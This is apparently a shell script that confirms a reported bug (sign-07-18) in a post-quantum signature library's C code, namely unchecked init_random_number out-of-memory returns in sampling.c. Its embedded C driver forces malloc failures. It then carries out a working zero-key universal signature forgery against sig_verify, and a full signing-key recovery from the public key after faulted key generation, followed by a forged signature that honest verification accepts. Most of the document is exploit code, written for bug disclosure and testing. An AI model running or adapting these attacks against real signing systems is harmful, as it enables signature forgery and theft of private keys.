#!/bin/sh
# sign-07-18 (GitHub #625): sampling.c across all 6/6 Reference and Optimized CS
# trees discards init_random_number() (H_Init / G_Init) OOM return codes in
# SampleInBall, RejNTTPoly (ExpandA), RejBoundedPoly (ExpandS), and SampleSign:
#   1. A single init_random_number OOM on SampleInBall inside sig_verify enables
#      0-key universal forgery on any chosen message against any honest pk.
#   2. Persistent init_random_number OOM across ExpandS inside sig_keygen exposes
#      the complete signing key from public pk = (rho0, t1) alone, enabling
#      universal unfaulted forgeries accepted by honest sig_verify.
set -eu
ulimit -c 0 2>/dev/null || true

ROOT=$(CDPATH= cd -- "$(dirname -- "$0")/.." && pwd)
ID="sign-07-18"

bad() { printf 'NOT CONFIRMED %s: %s\n' "$ID" "$1" >&2; exit 1; }
skip() { printf 'SKIP %s: %s\n' "$ID" "$1"; exit 77; }

for tool in gcc python3; do
    command -v "$tool" >/dev/null 2>&1 || skip "$tool unavailable"
done

CLANG=""
for c in /usr/bin/clang clang; do
    if command -v "$c" >/dev/null 2>&1 && "$c" --version 2>/dev/null | grep -q 'Target: x86_64'; then
        CLANG=$c
        break
    fi
done
[ -n "$CLANG" ] || skip "host x86_64 clang unavailable"

IMPL_REAL="$ROOT/sign-07/Implementations"
[ -d "$IMPL_REAL/Reference_Implementation/CS-128" ] || skip "sign-07 trees missing"

tmp=$(mktemp -d "${TMPDIR:-/tmp}/sign07_rng_oom.XXXXXX")
trap 'rm -rf "$tmp"' EXIT INT TERM
ln -s "$IMPL_REAL" "$tmp/impl"
IMPL="$tmp/impl"

mkdir -p "$tmp/inc"
cat > "$tmp/inc/NTT.h" <<'EOF'
#ifndef NGCC_NTT_FORWARD_H
#define NGCC_NTT_FORWARD_H
#define MultiplyNTT MultiplyNTT_unused_decl
#include "ntt.h"
#undef MultiplyNTT
#endif
EOF

# 1. Source audit across all 6 Reference and Optimized trees
PYTHONDONTWRITEBYTECODE=1 python3 -B - "$IMPL" <<'PY' || bad "source audit failed"
import hashlib, pathlib, sys

impl = pathlib.Path(sys.argv[1])
ref128 = impl / "Reference_Implementation" / "CS-128"
for fam in ("Reference_Implementation", "Optimized_Implementation"):
    for lvl in ("128", "256", "512"):
        d = impl / fam / f"CS-{lvl}"
        for fn in ("sampling.c", "cs.c", "symmetric.h"):
            assert (d / fn).read_bytes() == (ref128 / fn).read_bytes(), (fam, lvl, fn)

lines = (ref128 / "sampling.c").read_text(encoding="utf-8").splitlines()
assert "H_Init(&state, rho, HBYTES);" in lines[18], lines[18]
assert "G_Init(&state, rho, SEEDBYTES + 2);" in lines[171], lines[171]
assert "H_Init(&state, rho, SEEDBYTES + 2);" in lines[251], lines[251]
assert "H_Init(&state, rho, HBYTES + 2);" in lines[870], lines[870]

sym = (ref128 / "symmetric.h").read_text(encoding="utf-8")
assert "#define H_Init   init_random_number" in sym
assert "#define G_Init   init_random_number" in sym
sha = hashlib.sha256((ref128 / "sampling.c").read_bytes()).hexdigest()
print(f"source: 6/6 Reference/Optimized trees share identical sampling.c ({sha[:16]}) with 4 unchecked H_Init/G_Init calls (:19, :172, :252, :871)")
PY

# 2. Live C verification driver using -Wl,--wrap=init_random_number,--wrap=malloc
#    so real drng.c:SM3_DRNG_Instantiate fails its 55-byte malloc on targeted calls.
cat > "$tmp/drv_oom.c" <<'EOF'
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include "SIG_AlgorithmInstance.h"
#include "params.h"
#include "cs.h"
#include "sampling.h"
#include "ntt.h"
#include "bits-hints.h"
#include "conversion.h"
#include "encodings.h"
#include "symmetric.h"
#include "drng.h"

int __real_init_random_number(DRNG_ctx *ctx, const unsigned char *seed, unsigned long long len);
void *__real_malloc(size_t sz);

static int g_in_drng_init = 0;
static int g_init_idx = 0;
static int g_fail_lo = -1;
static int g_fail_hi = -1;
static int g_oom_triggered = 0;

void *__wrap_malloc(size_t sz) {
    if (g_in_drng_init && g_init_idx >= g_fail_lo && g_init_idx <= g_fail_hi) {
        g_oom_triggered++;
        return NULL;
    }
    return __real_malloc(sz);
}

int __wrap_init_random_number(DRNG_ctx *ctx, const unsigned char *seed, unsigned long long len) {
    g_init_idx++;
    g_in_drng_init = 1;
    int rc = __real_init_random_number(ctx, seed, len);
    g_in_drng_init = 0;
    return rc;
}

static void arm_oom(int lo, int hi) {
    g_init_idx = 0;
    g_fail_lo = lo;
    g_fail_hi = hi;
    g_oom_triggered = 0;
}

static void disarm_oom(void) {
    g_fail_lo = -1;
    g_fail_hi = -1;
}

/* Attack 1: Build a universal 0-key forgery for arbitrary (pk, msg) that passes
 * sig_verify whenever SampleInBall's single init_random_number call hits OOM. */
static int forge_verify_oom_sig(uint8_t sig_out[SIGNATUREBYTES],
                                const uint8_t pk[PUBLICKEYBYTES],
                                const uint8_t *msg, size_t mlen) {
    poly c0, cp, zero_y[k + l + 1], w0[k], w1[k], cp_par;
    int32_t coords[tau];
    uint8_t dummy_seed[HBYTES] = {0};
    uint8_t hpk[HBYTES];
    uint8_t buf[HBYTES + 128];
    uint8_t mu[HBYTES + k * POLYW_PACKEDBYTES + n / 8];
    uint8_t cwave[POLYC_PACKEDBYTES];

    if (mlen > 128) return -1;
    memset(zero_y, 0, sizeof(zero_y));
    memset(w0, 0, sizeof(w0));

    /* Publicly precompute fixed c0 produced by SampleInBall on zeroed DRNG_ctx */
    arm_oom(1, 1);
    SampleInBall(&c0, coords, dummy_seed);
    disarm_oom();

    /* With z = 0, CS_Verify computes cp = z[0] - c0 = -c0 and w0 = 0 */
    SubPoly(&cp, &zero_y[0], &c0);
    ExchangeModulus(w0, cp);
    HighBitsVector(w1, w0);
    hModpVector(w1, w1, zero_y + l + 1, 0);
    CheckParityPoly(&cp_par, cp);

    H(hpk, HBYTES, pk, PUBLICKEYBYTES);
    memcpy(buf, hpk, HBYTES);
    memcpy(buf + HBYTES, msg, mlen);
    H(mu, HBYTES, buf, HBYTES + mlen);
    w1Encode(mu + HBYTES, w1);
    SimpleBitPack(mu + HBYTES + k * POLYW_PACKEDBYTES, &cp_par, 1);
    H(cwave, HBYTES, mu, sizeof(mu));

    return sigEncode(sig_out, cwave, zero_y);
}

/* Attack 2: Recover full signing key sk_rec from public pk = (rho0, t1) alone
 * when sig_keygen experienced OOM across ExpandS. */
static int recover_sk_from_pk_only(uint8_t sk_rec[SECRETKEYBYTES],
                                   const uint8_t pk[PUBLICKEYBYTES]) {
    uint8_t rho0[SEEDBYTES], tr[HBYTES], zero_rho1[HBYTES] = {0}, dummy_K[SEEDBYTES] = {0x42};
    poly t1_pk[k], A0[k][l], s_rec[l], e_rec[k], t[k], t0_rec[k], t1_rec[k];

    pkDecode(rho0, t1_pk, pk);
    disarm_oom();
    ExpandA(A0, rho0);

    arm_oom(1, l + k);
    ExpandS(s_rec, e_rec, zero_rho1);
    disarm_oom();

    for (int i = 0; i < l; i++) t0_rec[i] = NTT(&s_rec[i]);
    MatrixVectorNTT(t, A0, t0_rec);
    for (int i = 0; i < k; i++) INTT(&t[i]);
    AddVector(t, t, e_rec);
    LazyReductionVector(t);
    Power2RoundVector(t1_rec, t0_rec, t);

    if (memcmp(t1_rec, t1_pk, sizeof(t1_pk)) != 0) return -1;
    H(tr, HBYTES, pk, PUBLICKEYBYTES);
    skEncode(sk_rec, rho0, dummy_K, tr, s_rec, e_rec, t0_rec, t1_rec);
    return 0;
}

int main(void) {
    uint8_t seed1[48], seed2[48];
    for (int i = 0; i < 48; i++) { seed1[i] = (uint8_t)(0x11 + i); seed2[i] = (uint8_t)(0x81 + i); }

    /* --- Attack 1: Single SampleInBall OOM in sig_verify --- */
    disarm_oom();
    init_random_number(&drng_algorithm, seed1, sizeof(seed1));
    uint8_t honest_pk[PUBLICKEYBYTES], honest_sk[SECRETKEYBYTES], forged_sig[SIGNATUREBYTES];
    unsigned long long pklen = sizeof(honest_pk), sklen = sizeof(honest_sk);
    if (sig_keygen(honest_pk, &pklen, honest_sk, &sklen) != 0) return 2;

    unsigned char target_msg[] = "ATTACK 1: 0-key universal forgery under single SampleInBall OOM";
    int enc_rc = forge_verify_oom_sig(forged_sig, honest_pk, target_msg, sizeof(target_msg) - 1);
    if (enc_rc != 0) return 3;

    /* Unfaulted sig_verify MUST reject */
    disarm_oom();
    int v_unfaulted = sig_verify(honest_pk, pklen, forged_sig, SIGNATUREBYTES,
                                 target_msg, sizeof(target_msg) - 1);
    /* In sig_verify, ExpandA makes k*l init_random_number calls; call k*l + 1 is SampleInBall */
    arm_oom(k * l + 1, k * l + 1);
    int v_single_oom = sig_verify(honest_pk, pklen, forged_sig, SIGNATUREBYTES,
                                  target_msg, sizeof(target_msg) - 1);
    int v_oom_cnt = g_oom_triggered;
    disarm_oom();

    if (v_unfaulted == 0 || v_single_oom != 0 || v_oom_cnt != 1) return 4;

    /* --- Attack 2: ExpandS OOM in sig_keygen -> full signing-key recovery from pk alone --- */
    init_random_number(&drng_algorithm, seed2, sizeof(seed2));
    uint8_t victim_pk[PUBLICKEYBYTES], victim_sk[SECRETKEYBYTES];
    /* In sig_keygen, ExpandA makes k*l calls; calls k*l + 1 .. k*l + l + k are ExpandS */
    arm_oom(k * l + 1, k * l + l + k);
    int kg_rc = sig_keygen(victim_pk, &pklen, victim_sk, &sklen);
    int kg_oom_cnt = g_oom_triggered;
    disarm_oom();
    if (kg_rc != 0 || kg_oom_cnt != (l + k)) return 5;

    uint8_t sk_rec[SECRETKEYBYTES], rec_sig[SIGNATUREBYTES];
    unsigned long long rec_siglen = sizeof(rec_sig);
    if (recover_sk_from_pk_only(sk_rec, victim_pk) != 0) return 6;

    unsigned char msg2[] = "ATTACK 2: forged from pk alone and verified by unfaulted sig_verify";
    int sign_rc = sig_sign(sk_rec, sizeof(sk_rec), msg2, sizeof(msg2) - 1, rec_sig, &rec_siglen);
    int unfaulted_v2 = sig_verify(victim_pk, pklen, rec_sig, rec_siglen, msg2, sizeof(msg2) - 1);
    if (sign_rc != 0 || unfaulted_v2 != 0) return 7;

    printf("verify_forgery(enc=%d unfaulted_v=%d single_oom_v=%d ooms=%d) "
           "keygen_keyrec(kg_rc=%d ooms=%d t1_match=1 sign_rc=%d unfaulted_verify=%d)\n",
           enc_rc, v_unfaulted, v_single_oom, v_oom_cnt,
           kg_rc, kg_oom_cnt, sign_rc, unfaulted_v2);
    return 0;
}
EOF

FL="-O2 -fno-builtin-malloc -fno-builtin-free -std=gnu11 -Wno-error=implicit-int -fcommon -w -I$tmp/inc -Wl,--wrap=init_random_number,--wrap=malloc"
CORE="auxfunc.c bits-hints.c conversion.c cs.c drng.c encodings.c ntt.c sampling.c"
REF128_API="$IMPL/Reference_Implementation/CS-128/SIG_AlgorithmInstance.c"
REF128_INC="-I$IMPL/Reference_Implementation/CS-128"

(cd "$IMPL/Reference_Implementation/CS-128" && gcc $FL -I. "$tmp/drv_oom.c" SIG_AlgorithmInstance.c $CORE -lm -o "$tmp/oom_ref128_gcc") &
(cd "$IMPL/Reference_Implementation/CS-128" && "$CLANG" $FL -I. "$tmp/drv_oom.c" SIG_AlgorithmInstance.c $CORE -lm -o "$tmp/oom_ref128_cl") &
(cd "$IMPL/Optimized_Implementation/CS-128" && gcc $FL -I. $REF128_INC "$tmp/drv_oom.c" "$REF128_API" $CORE -lm -o "$tmp/oom_opt128_gcc") &
(cd "$IMPL/Reference_Implementation/CS-256" && gcc $FL -I. "$tmp/drv_oom.c" SIG_AlgorithmInstance.c $CORE -lm -o "$tmp/oom_ref256_gcc") &
wait

for pair in \
    "Ref-CS-128-gcc oom_ref128_gcc" \
    "Ref-CS-128-clang oom_ref128_cl" \
    "Opt-CS-128-gcc oom_opt128_gcc" \
    "Ref-CS-256-gcc oom_ref256_gcc"
do
    set -- $pair
    label=$1; bin="$tmp/$2"
    out=$("$bin" 2>/dev/null) || bad "$label failed"
    printf '%s: %s\n' "$label" "$out"
done

echo "CONFIRMED $ID: unchecked init_random_number OOM in sampling.c across 6/6 CS trees enables single-fault 0-key sig_verify universal forgery and ExpandS-OOM full key recovery from pk alone"
exit 0
